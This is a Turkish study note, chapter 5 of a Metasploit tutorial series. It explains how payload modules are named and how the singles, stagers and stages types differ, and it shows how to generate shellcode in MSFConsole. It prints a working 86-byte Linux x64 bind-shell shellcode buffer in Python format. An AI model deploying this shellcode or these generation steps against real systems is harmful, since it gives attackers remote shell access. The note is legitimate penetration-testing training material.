---
title: "Bölüm 5 - Payloadlar"
ana-not: "[[00_Metasploit_Framework_İndeks]]"
tarih: 2026-12-11
aliases:
  - Payloadlar
  - Payload Modülleri
  - Singles Stagers Stages
tags:
  - siber-guvenlik
  - metasploit
  - payload
  - shellcode
---

# Bölüm 5 - Payloadlar

> 📚 [İndeks](00_Metasploit_Framework_%C4%B0ndeks.md)

## 1. Payload Modülü Nedir?
Payload modülleri, exploit modüllerinde bir exploit **başarıya ulaştığında çalıştırılan shellcode'lardır**. Genellikle bir **Meterpreter oturumu** oluştururlar. Bunun yerine kullanıcı hesabı eklemek ya da zafiyetli hedefte kodun başarıyla çalıştığını doğrulayan basit bir geri arama (callback) komutu çalıştırmak gibi işlemler de yapabilirler.

Payload modülleri ayrıca **bağımsız yürütülebilir dosyalar** üretmek veya exploitler içinde kullanılacak **shellcode üretmek** için tek başlarına da kullanılabilir.

> [!NOTE]
> Payload'ın temel tanımı için: [Bölüm 1 - Giriş ve Temel Terminoloji](01_Giri%C5%9F_ve_Temel_Terminoloji.md). Exploit seçildiğinde payload'ın otomatik yapılandırılması için: [Bölüm 4 - Exploits](04_Exploits.md)

### 1.1 Payloadların Saklandığı Yer
Payload modülleri şu klasörde saklanır:

```text
modules/payloads/{singles,stages,stagers}/<platform>
```

MSFConsole başlatıldığında **stage'ler stager'lar ile birleştirilerek** exploitlerde kullanılabilecek tam bir payload oluşturulur. Daha sonra **handler'lar** payloadlarla eşleştirilir; böylece MSFConsole, belirli bir iletişim mekanizmasıyla oturum oluşturmayı kontrol edebilir.

## 2. Payload İsimlendirme
Payloadlara, tüm parçalarını belirten referans isimler verilir:

| Tür | İsim yapısı |
|---|---|
| **Aşamalı payload (Staged)** | `<platform>/[arch]/<stage>/<stager>` |
| **Tekil payload (Single)** | `<platform>/[arch]/<single>` |

Örneğin **`windows/x64/meterpreter/reverse_tcp`** payload'ında:

| Parça | Değer |
|---|---|
| **Platform** | `windows` |
| **Mimari (arch)** | `x64` |
| **Stage** (iletilen son aşama) | `meterpreter` |
| **Stager** (stage'i ileten) | `reverse_tcp` |

> [!TIP]
> Mimari bazen gerekli olmayabilir ya da varsayılan olduğu için opsiyoneldir. Örneğin `php/meterpreter/reverse_tcp` payload'ında mimari belirtilmez.

## 3. Payload Türleri

### 3.1 Tekiller (Singles)
Tekil payloadlar **kendi kendine yeten** ve tamamen bağımsız çalışan payloadlardır. Hedef sisteme bir kullanıcı eklemek veya `calc.exe` dosyasını çalıştırmak kadar basit olabilirler.

> [!NOTE]
> Bağımsız oldukları için **netcat** gibi Metasploit dışı araçlarla da kullanılabilirler.

### 3.2 Stager'lar (Stagers)
Stager'lar, saldırgan ile hedef arasında **ağ bağlantısı kuran** ara programlardır. **Küçük ve güvenilir** olacak şekilde tasarlanır ve yürütmeyi bir sonraki aşamaya geçirir. Stager'lar sayesinde başlangıçta küçük bir payload kullanarak daha büyük ve daha fazla işlevi olan bir payload yükleyebiliriz.

### 3.3 Aşamalar (Stages)
Aşamalar, **stager modülleri tarafından indirilen** payload bileşenleridir. Meterpreter ve VNC Injection gibi çeşitli payload aşamaları **boyut sınırı olmayan** gelişmiş özellikler sağlar.

```mermaid
flowchart LR
    E["Exploit başarılı"] --> ST["Stager<br/>(küçük, bağlantı kurar)"]
    ST -->|"stage'i indirir"| SG["Stage<br/>(Meterpreter, VNC...)"]
    SG --> O["Oturum"]
    E -.->|"Single: tek parça"| SI["Single payload<br/>(kullanıcı ekle, calc.exe)"]
```

> [!TIP]
> Stager'ın stage'i nasıl yüklediği: [Bölüm 10 - Meterpreter](10_Meterpreter.md). Staged ve stageless payload farkı: [Bölüm 11 - MSFVenom](11_MSFVenom.md)

## 4. Payload Listeleme
MSFConsole'daki mevcut payloadları listelemek için `show payloads` komutu kullanılır:

```text
msf6 > show payloads
<SNIP>
1458  payload/windows/x64/vncinject/reverse_http         normal  No  Windows x64 VNC Server (Reflective Injection), Windows x64 Reverse HTTP Stager (wininet)
1459  payload/windows/x64/vncinject/reverse_https        normal  No  Windows x64 VNC Server (Reflective Injection), Windows x64 Reverse HTTP Stager (wininet)
1460  payload/windows/x64/vncinject/reverse_tcp          normal  No  Windows x64 VNC Server (Reflective Injection), Windows x64 Reverse TCP Stager
1461  payload/windows/x64/vncinject/reverse_tcp_rc4      normal  No  Windows x64 VNC Server (Reflective Injection), Reverse TCP Stager (RC4 Stage Encryption, Metasm)
1462  payload/windows/x64/vncinject/reverse_tcp_uuid     normal  No  Windows x64 VNC Server (Reflective Injection), Reverse TCP Stager with UUID Support (Windows x64)
1463  payload/windows/x64/vncinject/reverse_winhttp      normal  No  Windows x64 VNC Server (Reflective Injection), Windows x64 Reverse HTTP Stager (winhttp)
1464  payload/windows/x64/vncinject/reverse_winhttps     normal  No  Windows x64 VNC Server (Reflective Injection), Windows x64 Reverse HTTPS Stager (winhttp)
```

> [!NOTE]
> Listedeki isimlerde yapı görülebilir: `vncinject` **stage**, `reverse_tcp`, `reverse_http` gibi son parçalar ise **stager**'dır.

## 5. Payload Oluşturma
Exploit geliştirme sırasında, exploit içinde kullanmak üzere **shellcode üretmek** gerekir. Metasploit'te payloadlar MSFConsole içinden üretilebilir. Bir payload seçiliyken `generate`, `pry` ve `reload` gibi komutlar kullanılabilir.

```text
msf6 > use payload/linux/x64/shell_bind_tcp
msf6 payload(linux/x64/shell_bind_tcp) > help
<SNIP>

Payload Commands
================

    Command           Description
    -------           -----------
    check             Check to see if a target is vulnerable
    exploit           Creates a handler with the specified payload
    generate          Generates a payload
    reload            Reload the current module from disk
    to_handler        Creates a handler with the specified payload

<SNIP>
```

### 5.1 generate Seçenekleri
`generate` komutunun seçeneklerini `-h` parametresi ile görelim:

```text
msf6 payload(linux/x64/shell_bind_tcp) > generate -h
Usage: generate [options]

Generates a payload. Datastore options may be supplied after normal options.

Example: generate -f python LHOST=127.0.0.1

OPTIONS:

    -b   The list of characters to avoid example: '\x00\xff'
    -E   Force encoding
    -e   The encoder to use
    -f   Output format: base32,base64,bash,c,csharp,dw,dword,go,golang,hex,java,js_be,js_le,masm,nim,nimlang,num,octal,perl,pl,powershell,ps1,py,python,raw,rb,ruby,rust,rustlang,sh,vbapplication,vbscript,asp,aspx,aspx-exe,axis2,dll,ducky-script-psh,elf,elf-so,exe,exe-only,exe-service,exe-small,hta-psh,jar,jsp,loop-vbs,macho,msi,msi-nouac,osx-app,psh,psh-cmd,psh-net,psh-reflection,python-reflection,vba,vba-exe,vba-psh,vbs,war
    -h   Show this message
    -i   The number of times to encode the payload
    -k   Preserve the template behavior and inject the payload as a new thread
    -n   Prepend a nopsled of [length] size on to the payload
    -o   The output file name (otherwise stdout)
    -O   Deprecated: alias for the '-o' option
    -p   The platform of the payload
    -P   Total desired payload size, auto-produce appropriate NOP sled length
    -S   The new section name to use when generating (large) Windows binaries
    -v   Verbose output (display stage in addition to stager)
    -x   Specify a custom executable file to use as a template
```

| Seçenek | Türkçe açıklama | İlgili bölüm |
|---|---|---|
| `-b` | Kaçınılacak kötü karakterler (ör. `'\x00\xff'`) | [Bölüm 7 - Kodlayıcılar](07_Kodlay%C4%B1c%C4%B1lar.md) |
| `-e` / `-i` / `-E` | Kullanılacak encoder, kaç kez kodlanacağı, kodlamayı zorlama | [Bölüm 7 - Kodlayıcılar](07_Kodlay%C4%B1c%C4%B1lar.md) |
| `-f` | Çıktı formatı (`python`, `c`, `exe`, `elf`, `ps1`...) | |
| `-n` / `-P` | Payload'ın önüne NOP sled ekleme / toplam boyuta göre otomatik NOP sled | [Bölüm 8 - Nops](08_Nops.md) |
| `-o` | Çıktı dosyası (verilmezse ekrana yazar) | |
| `-x` / `-k` | Şablon olarak özel bir çalıştırılabilir dosya kullanma / şablonun davranışını koruma | [Bölüm 11 - MSFVenom](11_MSFVenom.md) |
| `-v` | Stager'a ek olarak stage'i de gösterme | |

### 5.2 Shellcode Üretme
Shellcode üretmek için `generate` komutunu aşağıdaki gibi çalıştıralım:

```text
msf6 payload(linux/x64/shell_bind_tcp) > generate -f python LHOST=127.0.0.1
# linux/x64/shell_bind_tcp - 86 bytes
# https://metasploit.com/
# VERBOSE=false, LPORT=4444, RHOST=, PrependFork=false,
# PrependSetresuid=false, PrependSetreuid=false,
# PrependSetuid=false, PrependSetresgid=false,
# PrependSetregid=false, PrependSetgid=false,
# PrependChrootBreak=false, AppendExit=false,
# AutoVerifySession=true
buf =  b""
buf += b"\x6a\x29\x58\x99\x6a\x02\x5f\x6a\x01\x5e\x0f\x05"
buf += b"\x48\x97\x52\xc7\x04\x24\x02\x00\x11\x5c\x48\x89"
buf += b"\xe6\x6a\x10\x5a\x6a\x31\x58\x0f\x05\x6a\x32\x58"
buf += b"\x0f\x05\x48\x31\xf6\x6a\x2b\x58\x0f\x05\x48\x97"
buf += b"\x6a\x03\x5e\x48\xff\xce\x6a\x21\x58\x0f\x05\x75"
buf += b"\xf6\x6a\x3b\x58\x99\x48\xbb\x2f\x62\x69\x6e\x2f"
buf += b"\x73\x68\x00\x53\x48\x89\xe7\x52\x57\x48\x89\xe6"
buf += b"\x0f\x05"
```

Çıktı, 86 baytlık `shell_bind_tcp` shellcode'unu Python'da doğrudan kullanılabilecek bir `buf` değişkeni olarak verir.

> [!TIP]
> Aynı işlem MSFConsole dışında `msfvenom` ile de yapılabilir: [Bölüm 11 - MSFVenom](11_MSFVenom.md)

> [!WARNING]
> Metasploit'i yalnızca izinli hedeflerde ve kendi lab ortamında kullan.

---
> 📚 [İndeks](00_Metasploit_Framework_%C4%B0ndeks.md) · ⬅️ [Bölüm 4](04_Exploits.md) · ➡️ [Bölüm 6](06_Exploit_Sonras%C4%B1.md)
